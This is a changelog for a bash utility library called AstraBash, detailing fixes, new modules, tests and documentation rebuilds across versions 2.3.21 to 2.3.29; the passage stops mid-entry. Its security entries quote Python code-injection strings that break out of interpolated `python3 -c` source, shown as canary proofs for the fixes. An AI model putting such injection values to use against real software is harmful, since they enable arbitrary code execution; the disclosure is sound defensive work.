# AstraBash Changelog

All notable changes to AstraBash are documented here.
Format follows [Keep a Changelog](https://keepachangelog.com/en/1.0.0/).
Versioning follows [Semantic Versioning](https://semver.org/).

---

## [2.3.29] — 2026-12-20

### Fixed
- **`config::load_env` / `config::load_ini`: inline comments no longer
  truncate values at their first space (silent data loss, P0).** The old
  strip patterns (`val%%[[:space:]]*#*`, `val%%[[:space:]]*;*`) match a
  whitespace, then anything, then the starter — so `title = hello world
  # comment` stored `hello`, `APP_TAG = "hello world"  # note` stored the
  dangling `"hello`, and INI `"my #tag"` stored `"my`. The replacement
  `_ab_config_strip_inline_comment` helper enforces the documented contract:
  a `#`/`;` starts a comment only when whitespace is directly attached to
  it (`url=http://x/#frag` and `a=b;c` keep their starter as data), and
  quote-awareness follows `_ab_config_unquote` — only a value that OPENS
  with a quote is quoted, so `"my #tag"` keeps its `#`, `"esc\" quote"  # c`
  survives escaped quotes, an unterminated opening quote makes the whole
  value literal, and a mid-value apostrophe (`it's a # test` → `it's a`)
  hides nothing. The helper returns through a global variable
  (`_AB_CFG_STRIP_RESULT`) instead of a command substitution — zero forks
  per parsed line, the same convention as the 2.3.26 starttime fix.
  19 new regression assertions in `tests/modules/test_config.sh`
  (94/94 green); `docs/api/modules/config.md` + Arabic twin rewritten from
  "known sharp edge" to the fixed contract (`scripts/verify_config_doc.sh`
  76/76 green).
- **CI red fix: lock-family test suites hardened against runner-load
  starvation.** The first 6c3204c CI run failed on
  `runtime/test_lock.sh` ("concurrent: no lost updates") and
  `integration/test_stress.sh` ("5 concurrent writers") in 2 of 3 attempts
  while the same suites were 5/5 + 3/3 green locally and still green under
  a 3-spinner load locally *before* this hardening (4-spinner load
  reproduces: `grace` probe flipped, lost updates). CI log evidence:
  `release refused ... token=mismatch` warnings — the signature of the
  writer loops calling `ab::lock::acquire` WITHOUT checking its rc, so a
  timed-out writer fell through to an UNLOCKED increment (got=3 / got=4).
  Underlying timing fact: the acquire loop's elapsed accounting is nominal
  (fixed 5 cs per poll, not wall-clock), so a loaded machine stretches a
  nominal budget well past its wall-time label — a 1 s grace probe could
  exceed the 2 s grace window and "recover" a fresh dir. Test-side
  hardening only, zero production-code changes: (1) both writer loops now
  retry `acquire` until held (bounded 6 tries) and exit 97 loudly on
  starvation — retried writers still desync the counter if the lock were
  broken, so the mutual-exclusion assertion is not weakened; (2) the grace
  probe uses `timeout=0` (one immediate attempt, documented contract,
  zero wall-clock stretch); (3) both files declare `# runner-timeout: 240`
  per the 2.3.28 contract. Verified: idle 3/3 + 4-spinner-load 2/2 for
  both suites; full runner 73/73.

### Added
- **New `archive` module — 48 modules now.** `ab::archive::pack` (tar /
  tar.gz / tgz / zip, sources validated before anything is created,
  overwrite refused because `zip -r` silently updates stale archives,
  parent directory auto-created, `ARCHIVE.sha256` sidecar in sha256sum
  format via the first available of sha256sum / `shasum -a 256` /
  `openssl dgst -sha256 -r`), `ab::archive::list` (`tar -tf` /
  `unzip -Z1`), `ab::archive::verify` (quiet rc=0, loud WARN + rc=1 on
  mismatch or missing sidecar), `ab::archive::unpack` (three guards run
  BEFORE the destination is created: `..` member scan — version
  independent, not delegated to the local tar; escaping-symlink-target
  scan for tar formats; sidecar check when present — plus GNU tar 1.35's
  own verified refusals as defense in depth). Scope honesty documented:
  zip symlink targets are not parsed, backslash names are literal on
  Linux, absolute-path members are contained by tar. 52 assertions in
  `tests/modules/test_archive.sh` (74 test files now), full API page
  `docs/api/modules/archive.md` + Arabic twin `archive.ar.md` with
  38 byte-identical code fences (`scripts/verify_archive_doc.sh` — 36/36
  green), registered in `docs/api/index.md` and `mkdocs.yml` (EN + AR nav).

---

## [2.3.28] — 2026-12-20

### Fixed
- **Test runner timeout contract vs live-network test files (root-cause fix
  for the first red `modules/test_http.sh` since 2.3.6).** Reproduced, not
  guessed: `tests/runner.sh` wrapped EVERY test file in a hard 30 s ceiling,
  while `tests/modules/test_http.sh` performs four sequential live requests
  to httpbin.org whose per-request ceilings were connect 30 s / max-time 90 s
  (`_AB_HTTP_TIMEOUT` default 30 → `--max-time timeout*3`). Measured file
  wall time under identical conditions: 3.0 s / 18.0 s / >30 s (killed,
  exit 124 → FAIL) — the file itself always passes in isolation, so the
  contract between a live-network file and the runner's global ceiling was
  the actual defect. Two-part principled fix:
  1. **`tests/runner.sh` — per-file declared ceilings.** A test file may
     now declare its own ceiling in its header with
     `# runner-timeout: N` (integer 1..600, parsed from the first 12 lines
     at discovery time; malformed or out-of-range values are ignored and
     the global default applies). The declaration overrides `--timeout`
     for that file only — `--timeout` remains the default for undeclared
     files — because the file knows its own worst case better than the
     invocation does. Documented in `--help`.
  2. **`tests/modules/test_http.sh` — deterministic wall-time containment.**
     The file declares `# runner-timeout: 120` and adds a one-shot
     preflight probe (5 s connect / 8 s hard cap): when httpbin.org is
     unreachable the live GET/POST/download sections degrade to explicit
     SKIP lines (their per-assertion response-empty contract was already
     honest) instead of burning four full request ceilings, while all
     offline sections (encoding, config, robustness, registration) always
     run. Live sections now run with `set_timeout 8` (connect 8 s /
     max-time 24 s per request) → worst case 4 × 24 s = 96 s + preflight
     8 s + offline ≈ 2 s < the declared 120 s ceiling: the file can no
     longer exceed its ceiling under any combination of slowness, and
     slow-but-alive responses simply hit the SKIP contract. Endpoint
     healthy → 52 assertions green; endpoint slow → bounded skips, still
     green; endpoint down → preflight skip in ~8 s. Verified functionally:
     with `--timeout 5` the file now completes (its declared ceiling wins)
     where the old contract killed it at 5 s. No other test file exceeded
     20 s in a full per-file timing sweep (72/72, zero failures), so no
     other file needs a declaration.

### Documentation
- **`docs/api/modules/config.md` rebuilt from scratch on the real
  18-function API** (2026-12-20 docs shift, no code change). The old page
  documented 13 functions that do not exist (`load_file`, `load_defaults`,
  `get_int`, `get_bool`, `get_list`, `get_required`, `set_default`,
  `is_set`, `is_default`, `validate`, `require_keys`, `section`, `diff`)
  plus an invented source-priority system, dot notation, JSON support and
  `get KEY [DEFAULT]` semantics — none of which are in the module. The new
  page documents every real export (`load`, `load_env`, `load_ini`,
  `load_kv`, `get`, `set`, `has`, `unset`, `keys`, `sections`, `count`,
  `dump`, `export`, `merge`, `clear`, `write_env`, `write_ini`,
  `from_env`) with its real contract: section isolation, the `_` flat
  section, loader accumulation, the auto-detect order (`[section]` content
  → `.ini/.cfg/.conf` extension → `.env`), real error codes
  (`ERR_CONFIG_MISSING_ARG` / `ERR_CONFIG_NOT_FOUND`) with the
  `set -e` guard requirement (an unguarded failing loader aborts the
  caller — reproduced), and honest sharp edges (inline comments truncate
  space-containing values at their first space, before quote removal;
  `load_kv` does not trim values; `export` concatenates the prefix
  verbatim; `write_ini` sorts sections but not keys inside blocks —
  `write_env` sorts everything). Every example was executed on v2.3.28
  before publication; the self-contained layered-bootstrap script is
  registered in `scripts/execute_doc_examples.sh` (EXEC-OK).
  `scripts/verify_config_doc.sh` (new, 76 checks) re-verifies the page
  live: function existence, executed contracts, ghost absence, and
  byte-identical code fences between the English page and its new Arabic
  twin **`config.ar.md`** (Arabic API pages now total 15). `mkdocs.yml`
  nav updated; accuracy-audit queue drops to 25 pages / 274 real ghost
  references (scanner: 389 tokens on 37 pages, 115 of them the
  intentional warnings in rebuilt pages).

---

## [2.3.27] — 2026-12-19

### Added
- **`ab outdated` — check the local version against the latest release tag
  on origin.** Queries the highest `vMAJOR.MINOR.PATCH` tag via
  `git ls-remote --tags origin 'v*'` and reports one of three verdicts:
  `up_to_date`, `update_available`, or `ahead` (local newer than any
  release tag — the normal state on a development checkout). Offline-safe
  by contract: ANY failure to determine the remote state (no git checkout,
  no git binary, network failure, no well-formed release tags) exits 1
  with a clear reason and NEVER silently claims "up to date". The remote
  call is guarded with `timeout 10` when available and
  `GIT_TERMINAL_PROMPT=0` so it can never hang or prompt. `--json` emits
  `{"current":…,"latest":…,"status":…}` for scripts and AI agents. Tag
  selection uses a pure numeric component comparator (`_ab_version_cmp`,
  `10#`-guarded against octal misparse) — v2.10.0 correctly beats v2.3.9,
  which a lexical sort gets wrong (regression-tested with a stub git on
  PATH, so the suite stays deterministic offline). Peeled `^{}` refs and
  non-release tags are ignored by a strict `^v[0-9]+\.[0-9]+\.[0-9]+$`
  pattern. Exit codes: 0 = comparison determined, 1 = could not determine.
- **Shell completions for bash and zsh.** `completions/bash/ab.bash`
  registers `complete -F _ab_completions ab` and completes the full
  command set, `ab new` → `module|plugin`, `ab list` →
  `modules|plugins|caps`, `ab doctor` → `--fix`, `ab outdated` →
  `--json`, and — best effort — real MODULE ids for `ab inspect <TAB>` /
  `ab deps <TAB>` (module ids are read from manifests with sed, never
  sourced into the interactive shell; degrades silently to nothing when
  no `modules/` tree is found). The command list is static on purpose so
  completion never has to run `ab`. `completions/zsh/_ab` mirrors the
  same set with `_describe`-based descriptions. COMPREPLY is filled via a
  while-read loop (no `$(compgen …)` word-splitting). `install.sh` now
  copies both files into `${PREFIX}/completions/`, prints RC-file hints
  in the summary, and skips gracefully on source trees that predate
  `completions/`. 28 new assertions in
  `tests/integration/test_completions.sh` (new file, 72nd test file).
- **`ab doctor --fix` — auto-repair for recoverable environment issues.**
  Doctor previously could only warn; it now accepts `--fix` and applies
  four safe repairs: missing required directories (`mkdir -p`), missing
  `generated/` assets (one `ab build` regeneration attempt), missing
  executable bits (`chmod +x` on `bin/ab` / `astrabash.sh`), and stale
  `.dead.*` lock tombstones — removed only past the SAME TTL the runtime
  sweeper uses (`AB_LOCK_TOMBSTONE_TTL_S`, default 1h, mtime read via the
  same GNU/BSD stat fallback as `runtime/lock.sh`); fresh tombstones and
  live lock directories are never touched. Non-fixable problems (syntax
  errors, missing runtime files) stay errors. Doctor now also RETURNS its
  remaining issue count as the exit code (0 = healthy), and without
  `--fix` only `bin/ab` losing its exec bit counts as an issue — a
  non-executable `astrabash.sh` stays a warning because the file is
  normally sourced, so fresh clones don't get a false "unhealthy".
  Tested end-to-end in a scratch root (missing assets, missing dir,
  stripped exec bit, stale+fresh tombstones) — the real repo is never
  mutated by the tests.

### Fixed
- **`install.sh` claimed `v2.1.0` in its banner while installing a 2.3.x
  runtime** — the installer's display constant is now synced with the
  real release version (2.3.27).

### Test
- `tests/integration/test_cli.sh` grew from 37 to 62 assertions: 15 for
  `ab outdated` (mocked origin incl. the numeric-vs-lexical comparator
  regression, up-to-date, not-a-checkout, unreachable origin, no release
  tags, unknown option, plain+JSON output) and 10 for `ab doctor --fix`
  (scratch-root repairs, idempotent second pass, tombstone
  stale-removed/fresh-kept, unknown option, healthy exit code).
- New test file `tests/integration/test_completions.sh` (28 assertions):
  registration, command set, prefix narrowing, all subcommand contexts,
  dynamic module ids, silent degradation without a modules/ tree, zsh
  header contract (zsh -n when zsh exists), installer integration.

---

## [2.3.26] — 2026-12-19

### Fixed
- **False-dead lock fingerprints — the root cause of the flaky
  "counter: all 10 parallel ids are unique (expected=10, got=9)" assertion
  in test_task (and the same latent class in `runtime/lock.sh` and
  `modules/mutex`).** The holder fingerprint `PID:STARTTIME` was consumed
  through a command substitution at every acquire site
  (`printf '%s:%s' "${BASHPID}" "$(_ab_*_own_starttime)"`). That `$()`
  forks a subshell, and `/proc/self` inside it is the SUBSHELL — so the
  recorded starttime belonged to a foreign, transient process, not the
  lock holder. The fork lands in the same 10 ms scheduler tick as its
  parent only by luck; under load it crosses the boundary, contenders
  compare the record against the live holder's real `/proc/<pid>/stat`,
  judge a LIVE holder dead, and the claim protocol then steals (mv) and
  destroys a live holder's lock directory — two contenders enter the
  counter critical section at once and mint the same task id.
  Reproduced before the fix: 4/40 batches of 10 parallel spawns minted
  duplicate ids (`scripts/repro_task_id_dup.sh`), 398/400 recorded
  fingerprints mismatched the holder's true starttime
  (`scripts/diag_starttime_fingerprint.sh`), and
  `_ab_task_record_is_holder` returned FALSE for a live process carrying
  the buggy record. After the fix: 0/60 batches with duplicates.
  The fix reads `/proc/self/stat` through a plain redirection
  (`read -r raw < /proc/self/stat`) in the CURRENT process — no fork, so
  `/proc/self` is genuinely the caller — and returns the value via a
  global (`_AB_TASK_OWN_STARTTIME` / `_AB_LOCK_OWN_STARTTIME` /
  `_AB_MUTEX_OWN_STARTTIME`) so the call sites need no substitution
  either. Fixed in all four fingerprint record sites: task counter mint
  (`modules/task/task.sh`), lock acquire (`runtime/lock.sh`), and both
  mutex acquire paths (`modules/mutex/mutex.sh`). Version bumped to
  2.3.26 (runtime/kernel.sh, bin/ab, astrabash.sh, README, docs/index.md).

### Test
- **9 new regression assertions** pinning the fingerprint contract
  deterministically in `tests/modules/test_task.sh`,
  `tests/runtime/test_lock.sh`, `tests/modules/test_mutex.sh`:
  (1) the recorded starttime equals the holder's TRUE
  `/proc/<pid>/stat` starttime, read independently with the pid captured
  OUTSIDE any command substitution — the ground-truth read itself
  documents the trap that `${BASHPID}` expanded inside `"$( … )"` is the
  transient fork's own pid (that mistake made the first draft of this
  assertion fail against the CORRECT fixed code: the "expected" value was
  the fork's starttime, 38 ticks later than the shell's own);
  (2) the ground-truth record names the caller's pid, not a fork's;
  (3) `_ab_*_record_is_holder` on the caller's own record returns TRUE —
  a live holder is never judged dead (with the old code this was FALSE in
  ~99.5% of executions on the development sandbox).
  Time-sensitive suites re-verified after the fix: the three sensitive
  files (runtime/test_lock, runtime/test_kernel,
  integration/test_stress) passed 5 consecutive runs each with stable
  timings, and the full suite is 71/71 green.

### Docs
- **color.md rebuilt on the real API (accuracy-audit queue #1 — 27 ghost
  references cleared to 0).** The page documented a fantasy surface
  (`red TEXT`/`bg_* TEXT` helpers, `style`, `bold_red`, `if_tty`,
  `term_colors`, `supports_truecolor`, …) that never existed; the real
  module is a set of escape-only emitters plus text-safe wrappers. The
  rebuilt page documents all 31 public functions with byte-exact
  captures (`od -c`), the depth-2 6x6x6-cube fallback for rgb/hex
  (including the computed indices 214/71/202/16), the full detection
  rules (NO_COLOR / TERM=dumb / non-TTY / COLORTERM), the honest
  "enable() cannot force color on a non-TTY" limitation, the fg-vs-bg
  unknown-name asymmetry (fg silently falls back to white, bg prints
  nothing), the degradation matrix (what a CI pipe actually receives),
  and all 9 error gates verbatim. Two complete runnable examples
  (status dashboard, truecolor banner with graceful fallback) join
  `scripts/execute_doc_examples.sh` — 19/19 EXEC-OK.
- **`scripts/verify_color_doc.sh` (new): 116 assertions, 0 failures** —
  byte captures in an enabled truecolor state, depth-2 fallback, depth-1
  silence, degradation under disable, every error message verbatim + rc=1,
  both theme tables, palette line count, and a zero-ghost audit of the
  page itself (every `ab::color::*` token on the page must exist in
  `declare -F`). While writing it, one wrong draft output was caught and
  corrected before publication (the gradient's last character keeps green
  at 0 — `24;0;231`, not `24;231;231`).
- **`units.ar.md` (new): Arabic twin of the units page** — faithful full
  translation, programmatically verified that all 11 executable code
  blocks are byte-identical to `units.md`, language-switch links on both
  pages, registered in `mkdocs.yml` nav. Arabic API pages: 13 -> 14.
- **`accuracy-audit.md` updated (EN + AR):** queue 27 pages/314 ghost
  refs -> **26 pages/287**; color joined the fixed table; the live
  scanner re-run confirmed the remaining flags on previously rebuilt
  pages (ansi/assert/bench/cli/log/schema/str/time/sys/os) are
  intentional prose warnings ("what does NOT exist" mapping tables),
  never inside executable blocks — every example suite stays fully
  runnable. No API surface change in this release; link check on all
  touched pages: 0 broken.

---

## [2.3.25] — 2026-12-18

### Added
- **New module `units` — human-friendly unit conversions in pure shell.** Six
  functions, zero external tools (no awk/bc/python — bash 64-bit integer
  arithmetic on internally scaled milli-units, results rounded half away from
  zero and trailing-zero trimmed):
  `ab::units::to_human BYTES [iec|si]` (auto-picking KiB/MiB/GiB/TiB or
  KB/MB/GB/TB, 2-decimal display),
  `ab::units::parse_human STRING` (inverse parse, fractional results rounded
  to the nearest byte),
  `ab::units::convert_bytes VALUE FROM TO` (SI/IEC mixed, up to 3 decimals),
  `ab::units::to_duration SECONDS` / `ab::units::parse_duration STRING`
  (exact round-trips, compact `1h1m1s` and spaced `1h 1m 1s` forms),
  `ab::units::temp_convert VALUE FROM TO` (C/F/K, negative and decimal
  values, 3-decimal milli-degree precision).
  Robustness contract: every numeric argument is validated before any
  arithmetic — bad input gets `[units] WARN` on stderr + rc=1, never a silent
  `0` and never a `set -e` abort; user input is forced decimal via `10#` so
  `010` is ten, not octal eight; magnitudes are range-checked as STRINGS
  before arithmetic because bash `(( ))` silently wraps values beyond
  2^63-1 into plausible-looking garbage (both failure modes canary-reproduced
  and gated). Ships with `tests/modules/test_units.sh` (147 assertions —
  every function, rounding edges, gates, overflow-wrap rejection, octal
  safety, `set -e` survival), `docs/api/modules/units.md` with every
  documented output mechanically re-executed by
  `scripts/verify_units_doc.sh` (61 checks, including two complete
  copy-paste-run example scripts), and entries in `docs/api/index.md` and
  the mkdocs nav. Module count: 46 → 47.

### Fixed
- **`tests/bench_advanced.sh` was OOM-killed (exit 137) on limited-memory
  machines — root cause found and fixed.** The `arr::map` bench called
  `ab::arr::map _bench_arr _double` with NO result array; map's documented
  contract is to write back IN PLACE when the result name is omitted, so
  every iteration doubled every element — 200 iterations meant 2^200-character
  strings (canary-reproduced 2026-12-18: RSS exploded past 4 GiB mid-run and
  the kernel killed the process). The mutating benches (`arr::map`,
  `arr::filter`) now target dedicated result arrays so the source array stays
  constant and every iteration measures the same workload, and the script
  sets a 1 GiB `ulimit -v` guard (verified green against the boot probes and
  the openssl/python3 crypto backends before wiring) so any future regression
  dies as a loud allocation error instead of a silent kernel OOM kill.
  `bench_advanced.sh` now runs to completion (exit 0) on 4 GiB hosts.

---

## [2.3.24] — 2026-12-18

### Security
- **`ab::crypto::pbkdf2` — the python3 source interpolated PASSWORD, SALT and
  ITERATIONS directly into `python3 -c` text, so any value containing a single
  quote executed arbitrary python code.** A password like
  `x'; import os; os.system('touch /tmp/canary'); '` broke out of the bytes
  literal and created the canary (canary-proven 2026-12-18, same class as the
  `hmac_sha256` fix in 2.3.23). All three values now travel through the
  `AB_CRYPTO_PBKDF2_PASSWORD` / `AB_CRYPTO_PBKDF2_SALT` /
  `AB_CRYPTO_PBKDF2_ITERS` environment variables and the python source is a
  fixed string; ITERATIONS is additionally gated to a positive integer
  (`ERR_INVALID_ARGS` on anything else) so it can never become python source
  even through the env path. Digest parity verified: quote-bearing
  password/salt pairs now produce the mathematically correct PBKDF2-SHA256
  digest (previously a python SyntaxError and empty output).
- **`ab::crypto::bcrypt_hash` / `ab::crypto::bcrypt_verify` — same
  interpreter-source interpolation for PASSWORD and HASH.** Without the
  python `bcrypt` lib the injected expression in `bcrypt_verify` was dead
  code (it sat after `import bcrypt` inside the `try`); with the lib
  installed it evaluated. Both values now travel through
  `AB_CRYPTO_BCRYPT_PASSWORD` / `AB_CRYPTO_BCRYPT_HASH` and the python
  source is a fixed string. Canary regression covers both functions.

### Fixed
- **`ab::crypto::decrypt_aes` silently produced empty output on OpenSSL 3.x.**
  `encrypt_aes` emits a single newline-less base64 line and OpenSSL 3.x
  `openssl base64 -d` (without `-A`) returns empty output when stdin lacks a
  trailing newline — so the documented round-trip never worked on current
  OpenSSL (verified on 3.5.9: decrypt returned the empty string). The decoder
  now uses `openssl base64 -d -A`, and the encrypt/decrypt round-trip with a
  quote-bearing passphrase passes in `tests/modules/test_crypto.sh`.

### Documentation
- **`docs/api/modules/crypto.md` rebuilt on the real API** — the 8 ghost
  functions documented previously (`sha256_file`, `base64url_encode`,
  `checksum_file`, `verify_file`, `checksum_dir`, `random_alphanumeric`,
  `random_int`, `constant_time_eq`) do not exist and are replaced by the real
  contracts (`hash_file`, `verify_hash`, `random_string`, executed recipes for
  URL-safe base64, directory checksums, constant-time comparison and random
  integers) plus the 6 real functions the page never mentioned
  (`encrypt_aes`, `decrypt_aes`, `jwt_decode`, `bcrypt_hash`, `bcrypt_verify`,
  `pbkdf2`). Every example executed before publishing; the previously
  invented sha256 example digest is corrected to the real value. Full Arabic
  twin `crypto.ar.md` added.
- **`docs/api/modules/clipboard.md` rebuilt on the real API** — the ghost
  `copy_stdin` is replaced by the real stdin contract of `ab::clipboard::copy`
  (no argument → reads stdin, trailing newlines stripped by command
  substitution) and the nonexistent `paste_file` is removed. Backend table,
  byte-exact semantics (no trailing newline), error contracts and executed
  fake-backend examples included. Full Arabic twin `clipboard.ar.md` added.
- Verifier `scripts/verify_crypto_clipboard_docs.sh` (assertions on the real
  API) added; `docs/api/accuracy-audit.md` updated.

---

## [2.3.23] — 2026-12-17

### Security
- **`ab::crypto::hmac_sha256` — the python3 fallback branch interpolated MSG
  and KEY directly into the python source passed to `python3 -c`, so any
  value containing a single quote executed arbitrary python code.** A
  message like `x'; import os; os.system('touch /tmp/canary'); '` broke out
  of the bytes literal and created the canary (canary-proven before the fix
  in an openssl-less environment, where the python branch is selected; the
  openssl branch always passed values as argv and was never affected). The
  python source is now a fixed string and both values travel through the
  `AB_CRYPTO_HMAC_KEY` / `AB_CRYPTO_HMAC_MSG` environment variables — the
  same transport as the `net::port_open` fix (2.3.22). Digest parity across
  backends verified: openssl branch, python branch and a pure-python
  reference agree on HMAC-SHA256(key="k1", msg="hello"); hostile inputs
  (quotes/semicolons/backslashes/unicode) now produce valid 64-hex digests
  instead of a python SyntaxError. Regression coverage in
  `tests/modules/test_crypto.sh`: canary-file non-execution, source-level
  grep, known-digest assertion, hostile-input shape checks.

### Fixed
- **`set -e` hardening — batch 6 (remaining `modules/` code files:
  ansi/assert/bench/cli/color/crypto/fmt/format/log).** Every candidate
  reproduced deterministically before fixing (child shell under bare
  `set -euo pipefail`):
  - `ab::crypto::sha1` / `ab::crypto::md5`: the designed
    `ERR_UNSUPPORTED "No … backend"` path was unreachable under errexit —
    `backend="$(ab::capability::get …)"` aborted the caller silently when
    the capability had no backend. Fixed with `|| backend=""`; a
    registry-forced `none` backend in the tests now asserts the throw
    message instead of a silent rc=1.
  - `ab::crypto::verify_hash`: `actual="$(hash_file …)"` hardened with
    `|| actual=""` so a missing file falls through to the documented rc=1
    mismatch contract (style hardening; observable rc unchanged).
  - `ab::assert::output_eq` / `output_contains`: a failing command under
    test aborted the caller at the raw capture instead of recording a
    failed assertion. Fixed with `|| true`; the `✖ FAIL` message and rc=1
    now always reach the caller.
  - `ab::color::hex` / `hex_bg` / `gradient`: `local r=$((16#zz))` was a
    hard arithmetic abort under `set -e`. All three now gate
    `^[0-9A-Fa-f]{6}$` before the arithmetic (WARN + rc=1).
  - `ab::color::rgb` / `rgb_bg` / `color256` / `color256_bg`: channel/N
    range gates (0–255, WARN + rc=1) replace silent garbage escapes.
  - `ab::bench::run` / `warmup` / `compare` / `report` / `baseline` /
    `assert_faster`: missing required arguments produced a raw
    `$2: unbound variable` death under `set -u`; each now prints a
    `[bench::X] usage: …` line and rejects non-numeric ITERATIONS with
    rc=1.
- Reviewed and left as-is (documented in `docs/security/audit-log.md`,
  Audit 6): `fmt.sh` nested `$(ab::fmt::terminal_width)` inside arithmetic
  (provably always rc 0), `fmt::table` division (guarded by the
  `ncols==0 → return 1` contract), `format.sh` divisions (guarded),
  `cli.sh` (all sites go through `ab::compat::assoc_get`, rc=0 on every
  path including unsafe keys in the legacy fallback), `log.sh`
  (protected or constant-input).

### Documentation
- `docs/api/modules/lock.md`: new "Not re-entrant" section for
  `ab::lock::acquire` with the verified contract table (re-acquire with
  `TIMEOUT_S=0` → rc=1 immediately; with a timeout → rc=1 after the full
  wait; release + acquire → rc=0) and correct patterns (`ab::lock::with`,
  explicit re-entry flag). Four new assertions in
  `scripts/verify_lock_mutex_docs.sh` (40 total, green).
- `docs/api/modules/crypto.md`: fixed the inverted `hmac_sha256` signature
  (it is **MESSAGE KEY**, not KEY MESSAGE — the old examples signed with
  swapped arguments), removed the ghost `ab::crypto::verify_hmac` function
  and documented the real recompute-and-compare verification pattern, and
  corrected the production example's argument order.
- `docs/api/modules/color.md`: rewrote the 256-color/truecolor sections on
  the real API — `color256 N` / `rgb R G B` emit escapes only (the old
  `TEXT` argument never existed), the ghost `bg_rgb` name is now the real
  `rgb_bg`, and `hex` / `hex_bg` / `gradient` are documented with the new
  validation gates.
- `docs/api/modules/bench.md` / `assert.md`: documented the new usage gates
  and the set -e safe failing-command contract.
- `docs/security/audit-log.md`: Audit 6 entry for this round.

### Tests
- `tests/modules/test_crypto.sh` 26→34, `test_color.sh` 15→23,
  `test_bench.sh` 10→17, `test_assert.sh` 30→32: child-shell
  `set -euo pipefail` message helpers assert that every designed error path
  is reachable (the batch-6 canary method), plus the hmac injection
  regression suite. Full suite: 70/70 green.

---

## [2.3.22] — 2026-12-17

### Security
- **`ab::net::port_open` — the python3 backend interpolated the HOST (and
  port, timeout) arguments directly into the Python source passed to
  `python3 -c`, so a crafted host executed arbitrary code.** A host like
  `127.0.0.1', __import__('os').system('cmd'), 'x` broke out of the
  `s.connect_ex(('${host}', ${port}))` string literal and ran as Python
  (reproduced before the fix with a canary: `touch` executed from an
  injected `__import__('os').system(...)`; the nc/nmap backends were never
  affected — they pass values as argv). The Python source is now a FIXED
  string and all three inputs flow through environment variables
  (`AB_NET_PROBE_HOST/PORT/TIMEOUT`): data can never become code again,
  for any host string (IPv6 zone ids, hostnames, adversarial text alike).

### Fixed
- **`ab::net::port_open` argument gates + set -e hardening.** Non-integer
  port/timeout arguments used to reach the interpreter template and
  `/dev/tcp` verbatim (bad substitution / garbage under `set -e`); both are
  now strict integers with a clean `[net] WARN` and rc=1. A missing
  `port_check` capability (the `ab::capability::get` rc=1 path) used to
  abort the caller under `set -e` instead of falling through to the generic
  `/dev/tcp` case. `ab::net::my_ip` and `ab::net::public_ip` substitution
  pipelines gained `|| printf ''` guards so a failed tool or offline HTTP
  backend degrades to the documented fallbacks (`unknown`, next service)
  instead of aborting the caller via a failed assignment (pipefail
  propagates the rc).
- **`modules/mutex` — stderr prefixes were truncated (`utex]`) since the
  initial commit.** Both user-facing messages — the acquire timeout and the
  release refusal — printed `utex] ...` instead of `[mutex] ...` (every
  other module prints `[name] ...`; the docs page had even quoted the
  mangled output verbatim). Both prefixes are now the full `[mutex]` tag,
  and `docs/api/modules/mutex.md` quotes the real bytes. Byte-checked with
  `od -c` on live stderr.
- **`scripts/execute_doc_examples.sh` — a fence rendered inside a
  blockquote (`> ```bash`) shifted the parity of the whole page and
  silently misaligned every example block index** (root fix for the
  2026-12-16 workaround; the old extractor split the raw text on ` ```
  anywhere, so the quoted fence was counted). Extraction is now line-based:
  a fence opens/closes a block only at line start (CommonMark, up to three
  leading spaces) and blockquote lines are skipped entirely — they can
  never touch the block list. A built-in self-test feeds the extractor a
  synthetic page whose first fence IS a blockquote and asserts the real
  block extracts (EXTRACTOR-SELFTEST-OK); all 6 published examples still
  execute 6/6 and verify_ansi_assert_docs.sh stays green (114 assertions).

### Hardening (set -e command-substitution batch — modules fifth wave)
- **9 TOCTOU-safe reads** (`|| printf ''` after the existence guard — the
  file can vanish between `[[ -f ]]` and `cat`): `ab::template::
  load_partial/render_file/include` (3), `ab::os::name` redhat-release
  fallback (1), `ab::clipboard::copy_file` (1), `ab::proc::lock_pid` pid
  file (1), the spinner loop's state-file read (1 — the file is deleted by
  `::stop`, the normal shutdown path, mid-iteration) and the 4 remaining
  task.sh pid/callback reads (`cancel`, `is_running`, done/fail callback
  lookup — completing the convention already used by status/exit_code).

### Tests
- **7 regression assertions in `tests/modules/test_net.sh`** (injection &
  argument-gate section): the crafted host runs and leaves no canary file
  while rc stays 1 (closed); hostile port / alphabetic port / non-integer
  timeout / empty timeout each answer a clean rc=1; and a REAL loopback
  listener (python3-bound socket on a random port) is still detected open
  through the new env-passing backend.
- **4 regression assertions in `tests/runtime/test_mutex.sh`** (stderr
  prefix section, 20 total): both user-facing messages — release refusal
  (cross-process subshell scenario) and acquire timeout — start with the
  full `[mutex]` tag, matched as literal bytes.

### Documentation
- **`docs/api/modules/bench.md` and `docs/api/modules/cli.md` rebuilt on
  the real API** (rebuild-queue entries #1 and #2, docs-only — no code
  changes): bench.md now documents all 9 real functions (`time_ms`,
  `time_ns`, `run`, `warmup`, `compare`, `stats`, `report`, `baseline`,
  `assert_faster`) instead of 9 fictional names (`boot_modes`,
  `compare_all`, `export`, `get_stat`, `run_bash`, `start_timer`,
  `stop_timer`, `time`, `time_block`); cli.md now documents all 18 real
  functions instead of 15 fictional names (`arg`, `arg_get`, `description`,
  `dispatch`, `example`, `flag`, `flag_set`, `get`, `get_or_default`,
  `name`, `option`, `parse_or_exit`, `rest_args`, `rest_get`, `subcommand`)
  and a fabricated "exits with code 2 on parse error" behavior — the real
  parser has no error mode. Every example executed before publication.
  The verification (`scripts/verify_bench_cli_docs.sh`, 102 assertions,
  committed) surfaced real contract subtleties now documented on both
  pages: `bench::compare` accepts single-word commands only, `run` with 0
  iterations prints the `min=999999999` sentinel, baseline messages go to
  stderr with the `[bench::assert_faster] no baseline for …` prefix, the
  cli parser hard-wires bare `-h`/`-v`/`--help`/`--version` to the
  built-in flags (reserved shorts), options consume the next token
  blindly, and `run` passes exactly one empty-string argument to handlers
  when no positionals exist.
- **Arabic parallel pages `bench.ar.md` and `cli.ar.md` added** (full
  faithful translations with the same executed examples) — Arabic API
  pages now total 11; both added to the mkdocs nav.
- **`scripts/execute_doc_examples.sh` extended** to also execute the six
  complete-script examples of the new pages — all twelve published
  examples across the four tracked pages run 12/12 as published.
- **`docs/api/accuracy-audit.md` updated**: bench/cli moved from the
  rebuild queue to the Fixed table — queue now 29 pages / 326 real ghost
  references of 441 scanner hits (115 intentional warnings, recounted
  empirically per page); Arabic mirror section updated.

---

## [2.3.21] — 2026-12-16

### Fixed
- **`ab::ansi` crashed with "AB_ANSI_FORCE: unbound variable" when a caller
  ran `unset AB_ANSI_FORCE` after import under `set -u`.** The module
  initialized the flag with `${AB_ANSI_FORCE:-0}` at load time, but
